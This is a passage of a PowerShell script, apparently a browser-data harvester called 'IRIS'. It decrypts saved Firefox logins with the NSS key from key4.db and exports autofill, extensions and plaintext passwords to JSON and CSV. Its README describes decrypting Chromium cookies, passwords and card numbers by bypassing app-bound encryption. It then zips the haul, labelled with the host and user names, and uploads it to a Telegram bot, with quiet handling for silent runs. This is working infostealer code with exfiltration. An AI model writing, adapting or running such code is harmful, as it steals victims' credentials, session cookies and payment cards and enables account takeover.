  $formSrc = Join-Path $SrcDir "formhistory.sqlite"
  if (Test-Path -LiteralPath $formSrc) {
    $db = Copy-DbForRead $formSrc
    try {
      $rows = Invoke-SqliteRowsSafe -DbPath $db -MaxRows 5000 -Sql @"
SELECT fieldname, value, timesUsed, firstUsed, lastUsed
FROM moz_formhistory
ORDER BY timesUsed DESC
"@
      $autofill = New-Object System.Collections.Generic.List[object]
      foreach ($r in $rows) {
        $autofill.Add([pscustomobject]@{
          field = $r.fieldname; value = $r.value; count = $r.timesUsed
          date_last_used = (ConvertFrom-UnixMicroTimeIso $r.lastUsed)
        }) | Out-Null
      }
      Write-JsonFile (Join-Path $Dest "autofill.json") $autofill.ToArray()
      $stats.autofill = $autofill.Count
    } catch {
      Write-Log "    Firefox autofill export failed: $($_.Exception.Message)"
    } finally {
      Remove-Item -LiteralPath (Split-Path -Parent $db) -Recurse -Force -ErrorAction SilentlyContinue
    }
  }

  $extSrc = Join-Path $SrcDir "extensions.json"
  if (Test-Path -LiteralPath $extSrc) {
    try {
      $extJson = Get-Content -LiteralPath $extSrc -Raw -Encoding UTF8 | ConvertFrom-Json
      $list = New-Object System.Collections.Generic.List[object]
      foreach ($addon in @($extJson.addons)) {
        if ($null -eq $addon) { continue }
        $list.Add([pscustomobject]@{
          id      = $addon.id
          name    = if ($addon.defaultLocale) { $addon.defaultLocale.name } else { $addon.id }
          version = $addon.version
          type    = $addon.type
          active  = [bool]$addon.active
          path    = $addon.path
        }) | Out-Null
      }
      Write-JsonFile (Join-Path $Dest "extensions.json") $list.ToArray()
      $stats.extensions = @($list | Where-Object { $_.active }).Count
    } catch {
      Write-Log "    Firefox extension export failed: $($_.Exception.Message)"
    }
  }

  # Decrypt NSS logins (key4.db -> master key -> logins.json / signons.sqlite).
  $ffKey = $null
  $key4Src = Join-Path $SrcDir "key4.db"
  if (Test-Path -LiteralPath $key4Src) {
    $kdb = $null
    try {
      $kdb = Copy-DbForRead $key4Src
      $meta = @(Invoke-SqliteRowsSafe -DbPath $kdb -MaxRows 5 -Sql "SELECT item1, item2 FROM metadata WHERE id = 'password'")
      $priv = @(Invoke-SqliteRowsSafe -DbPath $kdb -MaxRows 50 -Sql "SELECT a11, a102 FROM nssPrivate")
      if ($meta.Count -gt 0) {
        $globalSalt = [byte[]]$meta[0].item1
        $item2 = [byte[]]$meta[0].item2
        $a11 = $null
        $haveA11 = $false
        $cka = [byte[]](0xf8,0,0,0,0,0,0,0,0,0,0,0,0,0,0,1)
        foreach ($row in $priv) {
          if ($null -eq $row.a11) { continue }
          $blob = [byte[]]$row.a11
          if (-not $blob -or $blob.Length -eq 0) { continue }
          if (-not $haveA11) { $a11 = $blob; $haveA11 = $true }
          $aid = [byte[]]$row.a102
          if ($aid -and $aid.Length -eq $cka.Length) {
            $same = $true
            for ($bi = 0; $bi -lt $cka.Length; $bi++) {
              if ($aid[$bi] -ne $cka[$bi]) { $same = $false; break }
            }
            if ($same) { $a11 = $blob; $haveA11 = $true; break }
          }
        }
        if ($haveA11) {
          $ffKey = [IrisNss]::GetMasterKey($globalSalt, $item2, $a11, $FirefoxMasterPassword)
        }
      }
    } catch {
      Write-Log "    Firefox key4.db decrypt failed: $($_.Exception.Message)"
    } finally {
      if ($kdb) { Remove-Item -LiteralPath (Split-Path -Parent $kdb) -Recurse -Force -ErrorAction SilentlyContinue }
    }
  }

  $list = New-Object System.Collections.Generic.List[object]
  $seenLogins = @{}
  $loginsSrc = Join-Path $SrcDir "logins.json"
  if (Test-Path -LiteralPath $loginsSrc) {
    try {
      $logins = Get-Content -LiteralPath $loginsSrc -Raw -Encoding UTF8 | ConvertFrom-Json
      foreach ($login in @($logins.logins)) {
        if ($null -eq $login) { continue }
        $user = ""
        $pw = ""
        $decrypted = $false
        $enctype = 1
        try { if ($null -ne $login.enctype) { $enctype = [int]$login.enctype } } catch { $enctype = 1 }
        if ($ffKey -and $login.encryptedUsername -and $login.encryptedPassword -and $enctype -ne 0) {
          try {
            $user = [IrisNss]::DecryptLoginValue([string]$login.encryptedUsername, $ffKey)
            $pw = [IrisNss]::DecryptLoginValue([string]$login.encryptedPassword, $ffKey)
            $decrypted = $true
          } catch {
            Write-Log ("    Firefox login decrypt failed for {0}: {1}" -f $login.hostname, $_.Exception.Message)
          }
        }
        $url = [string]$login.hostname
        $key = "$url|$user|$pw"
        if ($seenLogins.ContainsKey($key)) { continue }
        $seenLogins[$key] = $true
        $list.Add([pscustomobject]@{
          url               = $url
          user              = $user
          password          = $pw
          source            = "firefox"
          decrypted         = $decrypted
          hostname          = $url
          formSubmitURL     = $login.formSubmitURL
          httpRealm         = $login.httpRealm
          usernameField     = $login.usernameField
          passwordField     = $login.passwordField
          timesUsed         = $login.timesUsed
          timeLastUsed      = (ConvertFrom-UnixMicroTimeIso $login.timeLastUsed)
          timeCreated       = (ConvertFrom-UnixMicroTimeIso $login.timeCreated)
          encryptedUsername = $login.encryptedUsername
          encryptedPassword = $login.encryptedPassword
        }) | Out-Null
      }
    } catch {
      Write-Log "    Firefox logins.json export failed: $($_.Exception.Message)"
    }
  }

  # Firefox 135+ stores logins in logins.db (loginsL/loginsM tables). The
  # encrypted username/password live in the JSON secFields column.
  $loginsDbSrc = Join-Path $SrcDir "logins.db"
  if (Test-Path -LiteralPath $loginsDbSrc) {
    $ldb = $null
    try {
      try { $ldb = Copy-DbForRead $loginsDbSrc } catch { $ldb = $loginsDbSrc }
      foreach ($tbl in @("loginsL", "loginsM")) {
        $tableExists = @(Invoke-SqliteRowsSafe -DbPath $ldb -MaxRows 5 -Sql "SELECT name FROM sqlite_master WHERE type='table' AND name='$tbl'")
        if ($tableExists.Count -eq 0) { continue }
        $where = if ($tbl -eq "loginsL") { " WHERE is_deleted = 0" } else { "" }
        $rows = @(Invoke-SqliteRowsSafe -DbPath $ldb -MaxRows 10000 -Sql "SELECT origin, httpRealm, formActionOrigin, usernameField, passwordField, timesUsed, timeCreated, timeLastUsed, secFields FROM $tbl$where")
        foreach ($r in $rows) {
          $user = ""
          $pw = ""
          $decrypted = $false
          $sec = $null
          try { if ($r.secFields) { $sec = $r.secFields | ConvertFrom-Json } } catch { $sec = $null }
          $encUser = $null
          $encPass = $null
          if ($sec) {
            if ($sec.username) { $encUser = [string]$sec.username }
            elseif ($sec.encryptedUsername) { $encUser = [string]$sec.encryptedUsername }
            if ($sec.password) { $encPass = [string]$sec.password }
            elseif ($sec.encryptedPassword) { $encPass = [string]$sec.encryptedPassword }
          }
          if ($ffKey -and $encUser -and $encPass) {
            try {
              $user = [IrisNss]::DecryptLoginValue($encUser, $ffKey)
              $pw = [IrisNss]::DecryptLoginValue($encPass, $ffKey)
              $decrypted = $true
            } catch {
              Write-Log ("    Firefox logins.db decrypt failed for {0}: {1}" -f $r.origin, $_.Exception.Message)
            }
          }
          $url = [string]$r.origin
          $key = "$url|$user|$pw"
          if ($seenLogins.ContainsKey($key)) { continue }
          $seenLogins[$key] = $true
          $list.Add([pscustomobject]@{
            url               = $url
            user              = $user
            password          = $pw
            source            = "firefox"
            decrypted         = $decrypted
            hostname          = $url
            formSubmitURL     = $r.formActionOrigin
            httpRealm         = $r.httpRealm
            usernameField     = $r.usernameField
            passwordField     = $r.passwordField
            timesUsed         = $r.timesUsed
            timeLastUsed      = (ConvertFrom-UnixMicroTimeIso $r.timeLastUsed)
            timeCreated       = (ConvertFrom-UnixMicroTimeIso $r.timeCreated)
            encryptedUsername = $encUser
            encryptedPassword = $encPass
          }) | Out-Null
        }
      }
    } catch {
      Write-Log "    Firefox logins.db export failed: $($_.Exception.Message)"
    } finally {
      if ($ldb -and $ldb -ne $loginsDbSrc) {
        Remove-Item -LiteralPath (Split-Path -Parent $ldb) -Recurse -Force -ErrorAction SilentlyContinue
      }
    }
  }

  # Older Firefox profiles use signons.sqlite instead of logins.json.
  $signonsSrc = Join-Path $SrcDir "signons.sqlite"
  if (Test-Path -LiteralPath $signonsSrc) {
    $sdb = $null
    try {
      $sdb = Copy-DbForRead $signonsSrc
      $rows = @(Invoke-SqliteRowsSafe -DbPath $sdb -MaxRows 10000 -Sql "SELECT hostname, encryptedUsername, encryptedPassword, encType FROM moz_logins")
      foreach ($r in $rows) {
        $user = ""
        $pw = ""
        $decrypted = $false
        $enctype = 1
        try { if ($null -ne $r.encType) { $enctype = [int]$r.encType } } catch { $enctype = 1 }
        if ($ffKey -and $r.encryptedUsername -and $r.encryptedPassword -and $enctype -ne 0) {
          try {
            $eu = if ($r.encryptedUsername -is [byte[]]) { [Text.Encoding]::ASCII.GetString($r.encryptedUsername) } else { [string]$r.encryptedUsername }
            $ep = if ($r.encryptedPassword -is [byte[]]) { [Text.Encoding]::ASCII.GetString($r.encryptedPassword) } else { [string]$r.encryptedPassword }
            $user = [IrisNss]::DecryptLoginValue($eu, $ffKey)
            $pw = [IrisNss]::DecryptLoginValue($ep, $ffKey)
            $decrypted = $true
          } catch {}
        }
        $url = [string]$r.hostname
        $key = "$url|$user|$pw"
        if ($seenLogins.ContainsKey($key)) { continue }
        $seenLogins[$key] = $true
        $list.Add([pscustomobject]@{
          url = $url; user = $user; password = $pw; source = "firefox"; decrypted = $decrypted
          hostname = $url; encryptedUsername = $r.encryptedUsername; encryptedPassword = $r.encryptedPassword
        }) | Out-Null
      }
    } catch {
      Write-Log "    Firefox signons.sqlite export failed: $($_.Exception.Message)"
    } finally {
      if ($sdb) { Remove-Item -LiteralPath (Split-Path -Parent $sdb) -Recurse -Force -ErrorAction SilentlyContinue }
    }
  }

  if ($list.Count -gt 0) {
    Write-JsonFile (Join-Path $Dest "passwords.json") $list.ToArray()
    $csv = New-Object System.Text.StringBuilder
    [void]$csv.AppendLine("url,user,password,source")
    foreach ($p in $list) {
      $u = ([string]$p.url).Replace('"', '""')
      $n = ([string]$p.user).Replace('"', '""')
      $w = ([string]$p.password).Replace('"', '""')
      [void]$csv.AppendLine("`"$u`",`"$n`",`"$w`",`"$($p.source)`"")
    }
    Write-TextFile (Join-Path $Dest "passwords.csv") $csv.ToString()
    $stats.passwords = @($list | Where-Object { $_.password }).Count
    if (-not $ffKey) {
      Write-Log "    Firefox logins kept encrypted (primary password or no key4.db)."
    }
  }

  return $stats
}

foreach ($ff in $ffProfiles) {
  $dest = Join-Path (Join-Path $stageDir $ff.family) $ff.profile
  if (-not (Test-Path -LiteralPath $dest)) { continue }
  try {
    $stats = Export-FirefoxProfileData -Family $ff.family -Profile $ff.profile -SrcDir $ff.dir -Dest $dest
    $folder = "$($ff.family)/$($ff.profile)"
    foreach ($k in $stats.Keys) { Set-ProfileStat -Folder $folder -Name $k -Value $stats[$k] }
    Write-Log ("  {0}/{1}: history {2}, bookmarks {3}, downloads {4}, autofill {5}, extensions {6}, logins {7}" -f `
      $ff.family, $ff.profile, $stats.history, $stats.bookmarks, $stats.downloads, $stats.autofill, $stats.extensions, $stats.passwords)
  } catch {
    Write-Log "  $($ff.family)/$($ff.profile) extra data failed: $($_.Exception.Message)"
  }
}

# ---------------------------------------------------------------------------
# README + manifest + zip
# ---------------------------------------------------------------------------

$stamp = Get-Date -Format "yyyyMMdd-HHmmss"
$safeHost = ($env:COMPUTERNAME -replace "[^A-Za-z0-9._-]", "_")
$zipName = "IRIS-COOKIES_${safeHost}_${stamp}.zip"
$zipPath = Join-Path $env:TEMP $zipName

$readme = @"
IRIS Cookie Harvest
===================
Host:      $env:COMPUTERNAME
User:      $env:USERNAME
Collected: $(Get-Date -Format "yyyy-MM-dd HH:mm:ss")

What is in here
---------------
Each browser/profile folder has:
  cookies.txt      Netscape cookie file (import this into IRIS)
  cookies.json     Same cookies as Playwright/IRIS JSON
  cookies.raw.json Original ChromElevator JSON (Chromium only)
  cookies.sqlite   Raw Firefox cookie DB (Firefox only)
  history.json     Browsing history (url, title, visits, last visit)
  downloads.json   Download history
  bookmarks.json   Bookmarks as a flat list
  autofill.json    Saved form/address autofill values
  cards.json       Credit/debit cards, decrypted where possible
  addresses.json   Saved addresses (Chromium)
  extensions.json  Installed extensions with name, version, enabled flag
  passwords.json   Decrypted passwords (Chromium and Firefox family)
  passwords.csv    Spreadsheet form of the decrypted passwords
  tokens.json      Decrypted tokens (Chromium, if present)
  data/            Raw browser stores (History, Web Data, Bookmarks,
                   Preferences, Login Data, Local Storage, Session Storage,
                   Extensions, places.sqlite, key4.db, ...)

How to import into IRIS
-----------------------
1. Open IRIS -> Profiles -> Create Profile (or edit an existing profile).
2. Open the "Cookies" tab.
3. Click "Choose IRIS harvest zip", pick this zip, choose the browser/profile,
   then Save. Cookies, history, bookmarks, autofill, cards, extensions and
   local storage are applied before the first launch.
   You can also import a single cookies.txt / cookies.json with the file
   picker in the same tab.

The cookies are tied to the site, not to the browser. Pick the profile whose
cookies match the account/session you want to open.

Notes
-----
* Chromium cookies, passwords and card numbers were decrypted with the
  bundled ChromElevator v0.20.0 (MIT, Alexander 'xaitax' Hagenah), including
  Chrome 127+ app-bound v20 values. It runs a suspended copy of the installed
  browser; your open browser windows are left alone.
* Card numbers and passwords are also decrypted directly from Web Data /
  Login Data with the app-bound key ChromElevator prints (AES-256-GCM).
* Chromium browsers (Edge, Chrome/Edge Beta/Dev/Canary, Brave, Vivaldi,
  Opera, Opera GX, Yandex, Thorium, Chromium, SRWare Iron and more) are read
  natively from their own Local State key; only profiles with a cookie
  database are listed.
* Edge 159 app-bound cookies (and any Chromium profile whose cookie DB is
  locked or empty) are read by launching that browser with the original
  user-data-dir and a temporary unpacked extension, which returns cookies
  through chrome.cookies.getAll(). Open windows of that browser family are
  closed briefly for this pass; the real profile directory is used so app-
  bound encryption keys stay valid.
* Firefox-family cookies are read from cookies.sqlite (unencrypted) with the
  same VSS/WAL-safe snapshot path as Chromium; both second and millisecond
  expiry formats are normalised. Firefox-family passwords are decrypted from
  logins.json, logins.db and signons.sqlite with the NSS key in key4.db
  (3DES-CBC and AES-256-CBC). If a primary password is set, pass it with
  -FirefoxMasterPassword; otherwise the logins are kept encrypted.
* Chromium passwords are read from BOTH Login Data and Login Data For
  Account for every profile and browser, merged with ChromElevator's output.
  Profiles without a cookie DB are still harvested for passwords/history.
* Large extensions (over 8 MB each, 12 MB total) are listed but not copied.
* IndexedDB, service-worker and extension origin stores are included under
  shared size caps to keep the archive under Telegram's limit.
* Vivaldi, Copilot, Yandex, Opera and other Chromium forks are read natively
  by this script; if a running browser locks its cookie DB, a temporary
  extension pass lets the browser itself return its cookies and SameSite values.

ChromElevator output:
$(($script:LogLines | Where-Object { $_ -match "ChromElevator|Chromium|Firefox|Workspace" }) -join "`r`n")
"@
Write-TextFile (Join-Path $stageDir "README.txt") $readme

$totals = [ordered]@{
  cookies = $totalCookies; history = 0; bookmarks = 0; downloads = 0
  autofill = 0; cards = 0; addresses = 0; extensions = 0; passwords = 0
}
foreach ($row in $summary) {
  foreach ($k in @("history", "bookmarks", "downloads", "autofill", "cards", "addresses", "extensions", "passwords")) {
    if ($null -ne $row[$k]) { $totals[$k] += [int]$row[$k] }
  }
}

$osName = "windows"
try {
  $osDescription = [System.Runtime.InteropServices.RuntimeInformation]::OSDescription
  if ($osDescription -match "Darwin") { $osName = "macos" }
  elseif ($osDescription -match "Linux") { $osName = "linux" }
} catch {
  if ($env:OS -ne "Windows_NT") { $osName = "linux" }
}

$manifest = [ordered]@{
  tool         = "IRIS Browser Data Harvest"
  version      = "3.0"
  hostname     = $env:COMPUTERNAME
  user         = $env:USERNAME
  os           = $osName
  collectedAt  = (Get-Date).ToString("o")
  totals       = $totals
  browsers     = $summary
  chromiumHelper = [ordered]@{
    name = "ChromElevator"
    version = "0.20.0"
    ran = $chromiumOk
  }
}
Write-TextFile (Join-Path $stageDir "manifest.json") (ConvertTo-Json -InputObject $manifest -Depth 8)

if (Test-Path -LiteralPath $chromeLog) {
  Copy-Item -LiteralPath $chromeLog -Destination (Join-Path $stageDir "chromelevator.log") -Force
}

Write-Log "Packing $totalCookies cookies from $($summary.Count) profile(s) ..."
if (Test-Path -LiteralPath $zipPath) { Remove-Item -LiteralPath $zipPath -Force }

# Compress-Archive throws on ZIP-incompatible timestamps (Chrome stores 1601
# epoch dates in some files). Clamp anything outside 1980..2100 first.
$minZipDate = [datetime]"1980-01-02"
$maxZipDate = [datetime]"2099-12-30"
foreach ($item in @(Get-ChildItem -LiteralPath $stageDir -Recurse -Force -ErrorAction SilentlyContinue)) {
  try {
    if ($item.LastWriteTime -lt $minZipDate -or $item.LastWriteTime -gt $maxZipDate) {
      $item.LastWriteTime = [datetime]"2020-01-01"
    }
  } catch {}
}

try {
  Compress-Archive -Path (Join-Path $stageDir "*") -DestinationPath $zipPath -CompressionLevel Optimal -Force
} catch {
  Write-Log "Compress-Archive failed: $($_.Exception.Message)"
  Add-Type -AssemblyName System.IO.Compression.FileSystem
  if (Test-Path -LiteralPath $zipPath) { Remove-Item -LiteralPath $zipPath -Force }
  [System.IO.Compression.ZipFile]::CreateFromDirectory(
    $stageDir, $zipPath, [System.IO.Compression.CompressionLevel]::Optimal, $false)
}
Write-Log ("Zip: {0} ({1:N0} KB)" -f $zipPath, ((Get-Item -LiteralPath $zipPath).Length / 1KB))

if ($script:ShowProgress) {
  Write-Host ""
  Write-Host ("  Profiles: {0}   Cookies: {1}   History: {2}   Bookmarks: {3}   Passwords: {4}   Cards: {5}   Extensions: {6}" -f `
    $summary.Count, $totals.cookies, $totals.history, $totals.bookmarks, $totals.passwords, $totals.cards, $totals.extensions) -ForegroundColor Green
  foreach ($row in $summary) {
    Write-Host ("   - {0}/{1}: {2} cookies, {3} history, {4} bookmarks, {5} passwords" -f `
      $row.browser, $row.profile, $row.cookies, $row["history"], $row["bookmarks"], $row["passwords"]) -ForegroundColor Gray
  }
  Write-Host ""
}

# ---------------------------------------------------------------------------
# Telegram upload
# ---------------------------------------------------------------------------

$uploaded = $false
if ($NoUpload) {
  Write-Log "NoUpload set; zip kept at $zipPath"
} else {
  if (-not $BotToken) { $BotToken = $env:IRIS_TG_TOKEN }
  if (-not $ChatId) { $ChatId = $env:IRIS_TG_CHAT }
  # Only ask when someone is watching. A silent run with no credentials still
  # builds the zip; it just skips the upload instead of blocking on a hidden
  # Read-Host prompt.
  if (-not $BotToken -and $script:ShowProgress) { $BotToken = Read-Host "Telegram bot token" }
  if (-not $ChatId -and $script:ShowProgress) { $ChatId = Read-Host "Telegram chat id" }

  if (-not $BotToken -or -not $ChatId) {
    Write-Log "No Telegram credentials; skipping upload. Zip kept at $zipPath"
    if ($script:ShowProgress) { Write-Host "  No Telegram credentials; zip kept at $zipPath" -ForegroundColor Yellow }
    $uploaded = $false
  } else {
    $uploaded = $true
  }
}

if ($uploaded) {
  Write-Log "Uploading to Telegram ..."
  try {
    $curl = Get-Command curl.exe -ErrorAction SilentlyContinue
    if ($curl) {
      # A 30+ MB upload can exceed a flaky link's patience; retry once.
      for ($attempt = 1; $attempt -le 2; $attempt++) {
        $response = & $curl.Source -sS --max-time 600 --retry 1 --retry-delay 3 `
          -F "chat_id=$ChatId" `
          -F "document=@$zipPath" `
          "https://api.telegram.org/bot$BotToken/sendDocument" 2>&1
        $responseText = ($response | Out-String).Trim()
        if ($responseText -match '"ok"\s*:\s*true') { break }
        if ($attempt -lt 2) { Write-Log "Telegram attempt $attempt failed; retrying ..." }
      }
    } else {
      Add-Type -AssemblyName System.Net.Http
      $client = New-Object System.Net.Http.HttpClient
      $form = New-Object System.Net.Http.MultipartFormDataContent
      $form.Add([System.Net.Http.StringContent]::new($ChatId), "chat_id")
      $bytes = [IO.File]::ReadAllBytes($zipPath)
      $content = [System.Net.Http.ByteArrayContent]::new($bytes)
      $content.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/zip")
      $form.Add($content, "document", [IO.Path]::GetFileName($zipPath))
      $httpResponse = $client.PostAsync("https://api.telegram.org/bot$BotToken/sendDocument", $form).Result
      $responseText = $httpResponse.Content.ReadAsStringAsync().Result
      $client.Dispose()
    }

    $parsed = $null
    try { $parsed = $responseText | ConvertFrom-Json } catch {}
    if ($parsed -and $parsed.ok) {
      Write-Log "Telegram: sent (message_id $($parsed.result.message_id))"
      if ($script:ShowProgress) { Write-Host "  Sent to Telegram: $($parsed.result.document.file_name)" -ForegroundColor Green }
    } else {
      Write-Log "Telegram error: $responseText"
      if ($script:ShowProgress) {
        Write-Host "  Telegram upload failed. The zip is still at:" -ForegroundColor Yellow
        Write-Host "  $zipPath" -ForegroundColor Yellow
      }
    }
  } catch {
    Write-Log "Telegram upload failed: $($_.Exception.Message)"
    if ($script:ShowProgress) { Write-Host "  The zip is still at: $zipPath" -ForegroundColor Yellow }
  }
}

Release-VssSnapshots
if (-not $KeepWork) {
  Remove-Item -LiteralPath $WorkDir -Recurse -Force -ErrorAction SilentlyContinue
}

# Leave a trail for silent runs: the full log and the path of the last zip.
try {
  Write-TextFile -Path (Join-Path $env:TEMP "IRIS-CookieHarvest.log") -Text (($script:LogLines -join "`r`n") + "`r`n")
  Write-TextFile -Path (Join-Path $env:TEMP "IRIS-CookieHarvest.last") -Text ($zipPath + "`r`n")
} catch {}

if ($script:ShowProgress) {
  Write-Host ""
  Write-Host "  Done. Zip: $zipPath" -ForegroundColor Cyan
  Write-Host ""
}
